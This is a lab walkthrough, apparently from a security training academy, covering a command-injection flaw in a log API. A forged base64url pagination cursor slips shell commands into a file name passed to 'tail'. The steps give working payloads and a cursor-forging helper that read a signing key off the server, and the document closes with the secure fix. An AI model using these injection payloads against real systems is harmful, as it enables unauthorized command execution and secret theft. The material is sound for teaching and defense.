# Walkthrough — Automation API: a forged pagination cursor

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `logs-api-01`
(Debian, `/bin/sh` = dash)

## 1. Get a key and find the endpoint

1. Sign in to NexaOps as `marcus.chen` and open **Developers** (or **My account → API access**). Copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. In `/api/openapi.json`, `GET /v2/logs/{source}/entries` takes `limit` and a `cursor` that "is opaque".

## 2. Page through the archive normally

3. ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" "$NX/api/v2/logs/application/entries?limit=5"
   ```

   ```json
   {"count": 5, "entries": ["2026-11-30T00:11:03.066Z INFO  nexaops-api[3665]: ...", "..."],
    "file": "application-2026-11-30.log", "next_cursor": "eyJmaWxlIjoiYXBwbGljYXRpb24tMjAyNi0xMS0zMC5sb2ciLCJvZmZzZXQiOjZ9",
    "offset": 1, "source": "application"}
   ```

4. Send `next_cursor` back to get the next page. Then look inside it — `eyJ` is how base64 of `{"` starts:

   ```bash
   echo 'eyJmaWxlIjoiYXBwbGljYXRpb24tMjAyNi0xMS0zMC5sb2ciLCJvZmZzZXQiOjZ9' | tr '_-' '/+' | base64 -d 2>/dev/null; echo
   ```

   `{"file":"application-2026-11-30.log","offset":6}` — the "opaque" cursor is base64url JSON naming a file of the
   archive and the line to continue from. Nothing signs it.

## 3. Forge cursors

5. A small helper encodes any cursor (base64url: `-` and `_` instead of `+` and `/`, no `=` padding):

   ```bash
   cursor() { python3 -c 'import base64,json,sys; print(base64.urlsafe_b64encode(json.dumps({"file": sys.argv[1], "offset": 1}).encode()).decode().rstrip("="))' "$1"; }
   entries() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" "$NX/api/v2/logs/application/entries?limit=20&cursor=$(cursor "$1")"; echo; }
   ```

6. Ask for a file that does not exist:

   ```bash
   entries 'nope.log'
   ```

   `400`: `The log archive could not be read: tail: cannot open 'archive/nope.log' for reading: No such file or
   directory`. The worker runs `tail` on `archive/<file>`. `../conf/x` is refused (`The cursor is not valid for this
   log.`): a slash is not allowed — but the error shows the name is used inside quotes on a command line.

7. Close the quote and add a command:

   ```bash
   entries 'x";ls;"'
   ```

   The entries are now `archive` and `conf`: the command line was `tail -n +1 "archive/x";ls;"" | head -n 20`.
   `entries 'x";ls conf;"'` shows `archive-signing.key` and `archive.conf`.

## 4. Execute the objective

8. No slash is needed if the command changes directory first:

   ```bash
   entries 'x";cd conf;cat archive-signing.key;"'
   ```

   ```json
   {"count": 1, "entries": ["ask-62a2233c900465766f2d07c0"], "file": "x\";cd conf;cat archive-signing.key;\"",
    "next_cursor": null, "offset": 1, "source": "application"}
   ```

   `x$(cd conf;cat archive-signing.key)` works too without closing the quote — `$( )` runs inside double
   quotes — and the key comes back in the `tail: cannot open 'archive/xask-…'` error.

The same request as raw HTTP (cursor = base64url of `{"file":"x\";cd conf;cat archive-signing.key;\"","offset":1}`):

```http
GET /api/v2/logs/application/entries?limit=20&cursor=eyJmaWxlIjoieFwiO2NkIGNvbmY7Y2F0IGFyY2hpdmUtc2lnbmluZy5rZXk7XCIiLCJvZmZzZXQiOjF9 HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
```

## How completion is detected

The archive signing key is random and rotated on every reset. The Academy marks the lab solved when a
`logs.entries` response of `logs-api-01` in vulnerable mode — the entries or the error message — contains the
current key.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Paging with `limit` and the real `next_cursor` values still works, across days.
3. The forged cursor now answers `400` with `"The cursor is not valid for this log."` — for any file that is not in
   the archive index of that source.

## Why the fix works

```python
if name not in index[source]:                       # only the archive's own files of this source
    raise UserError(BAD_CURSOR)
lines = ctx.path("archive", name).read_text("utf-8", "replace").splitlines()
entries = lines[offset - 1:offset - 1 + limit]       # read natively: no tail, no head, no shell
```

The cursor is client-controlled input no matter how it is encoded. The worker now accepts only names it put in
the index itself and never builds a command line. NexaOps should also stop trusting the cursor: keep the
position on the server, or sign the cursor with an HMAC and verify it before decoding.
